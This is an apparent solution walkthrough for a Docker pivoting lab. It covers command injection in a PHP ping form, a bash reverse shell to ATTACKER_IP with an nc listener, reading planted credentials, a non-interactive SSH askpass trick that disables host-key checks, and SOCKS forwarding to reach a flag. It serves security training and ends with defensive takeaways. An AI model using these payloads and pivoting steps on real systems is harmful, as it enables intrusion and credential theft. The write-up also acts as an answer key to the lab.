# Remote Access Specialization Lab - Solution Walkthrough

This document walks through the lab end to end using the Docker-based build in this workspace.

## 1. Lab Setup

Start the stack first:

```bash
docker compose up --build -d
docker compose ps
```

The important addresses in this build are:

- Web server: `192.168.10.50` on the front network, also published on `http://localhost:8080`
- Dev server: `10.10.1.100` on the internal network, SSH on `2222`
- DB server: `10.10.1.200` on the internal network, SSH on `22`

The Docker host can reach the web tier directly through port `8080`. The internal hosts are only reachable from inside the lab networks.

## 2. Phase 1 - Command Injection on the Web Tier

Open `http://localhost:8080/` and submit the `ip` parameter in the diagnostic form. The backend runs:

```php
system("ping -c 4 " . $ip);
```

Because the input is concatenated into a shell command, you can append a reverse shell payload.

Start a listener on your attack box:

```bash
nc -lvnp 4444
```

Inject a payload such as:

```text
8.8.8.8; bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

Replace `ATTACKER_IP` with the IP of the system receiving the shell. After submission, you should get a shell as the web user.

If the shell is too limited, try upgrading it with:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

If the shell still has no PTY, keep going anyway. The lab images now include `python3`, so the upgrade usually works.

## 3. Phase 2 - Credential Discovery on the Web Host

Once inside the web container, inspect the filesystem for the backup script described in the spec:

```bash
cat /opt/scripts/db_backup.sh
```

That file reveals the internal development host and the credentials used for the next pivot.

In this build, the practical credentials are:

- User: `devuser`
- Password: `Dev-Access-2468`
- SSH port: `2222`
- Dev host: `10.10.1.100`

The file also documents the DB host at `10.10.1.200`.

## 4. Phase 3 - Pivot to the Dev Server

From the web shell, connect to the dev server over SSH:

Do not use plain `ssh` here. From the reverse shell, it will fail on host-key or password prompting.

If the shell has no tty, create a tiny askpass helper first:

```bash
cat >/tmp/askpass.sh <<'EOF'
#!/bin/sh
echo 'Dev-Access-2468'
EOF
chmod +x /tmp/askpass.sh
```

Then run SSH non-interactively:

```bash
DISPLAY=:0 SSH_ASKPASS=/tmp/askpass.sh SSH_ASKPASS_REQUIRE=force setsid -w ssh -tt -o PreferredAuthentications=password -o PubkeyAuthentication=no -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p 2222 devuser@10.10.1.100
```

Authenticate with `Dev-Access-2468`.

The `-tt` flag forces a pseudo-terminal, the authentication options force SSH to use the password instead of consuming agent keys first, and the askpass helper supplies the password when the reverse shell does not have a tty. The `StrictHostKeyChecking` options avoid the host key prompt that breaks non-interactive shells.

Why this matters:

- The dev server is the jump point into the internal `10.10.1.0/24` network.
- Its SSH daemon allows password authentication and TCP forwarding.
- This is the host that makes the DB server reachable.

Once connected, confirm the internal route and the DB host. Run these one at a time:

```bash
ip addr
ip route
ping -c 1 10.10.1.200
```

## 5. Phase 4 - Reach the DB Server

The DB server listens on SSH and exposes a web admin panel only on `127.0.0.1:5000`.

In the spec, this phase is meant to demonstrate forwarding and proxying. In the Docker build, the simplest path is:

```bash
ssh dba@10.10.1.200
```

That command should be run from the `devuser@dev-server` shell, not pasted onto the same line as the `ping` check. Enter the password when prompted.

The bundled lab uses a deliberately weak password on the DB host:

```text
password123
```

If you want to practice the brute-force step from the original spec, point a password list at the reachable SSH service from the dev pivot or run your preferred SSH auditing tool through the internal network path.

## 6. Phase 5 - Access the Local-Only Admin Panel

After logging into the DB host, the flag is visible through the localhost-only Flask app:

```bash
curl http://127.0.0.1:5000/
```

Or, if you want to browse it through a SOCKS proxy, create a dynamic forward from your attack machine to the internal network path you already control:

```bash
ssh -D 1080 -N dba@10.10.1.200
```

Then configure your browser or proxy tool to use `SOCKS5 127.0.0.1:1080` and open:

```text
http://127.0.0.1:5000
```

The page returns the lab flag. In this build the default value is:

```text
FLAG{pivoted_to_the_internal_panel}
```

## 7. Full Attack Chain Summary

The intended chain is:

1. Abuse command injection in `status.php`.
2. Catch a reverse shell on the web host.
3. Read `/opt/scripts/db_backup.sh` for pivot credentials.
4. SSH into the dev server on port `2222`.
5. Reach the DB server from the internal network.
6. Open the localhost-only admin panel on `127.0.0.1:5000`.
7. Recover the flag.

## 8. Defensive Takeaways

- The web tier fails because user input is passed directly into a shell command.
- The dev tier fails because it stores reusable credentials and allows forwarding without a stronger control.
- The DB tier fails because a sensitive service is reachable with weak credentials and exposes the secret in a local web app.
- The environment as a whole relies on password-based access instead of tighter authentication and segmentation.

## 9. Notes On This Docker Build

This workspace keeps the lab reproducible rather than fully hostile.

- The web application is published on `localhost:8080` for convenience.
- The dev and DB tiers are only reachable from the internal Docker network.
- The DB password is intentionally weak so you can reach the final phase without spending time on a long brute-force run.

If you want, you can harden this lab further by replacing the weak DB password with a wordlist target and keeping the rest of the walkthrough unchanged.
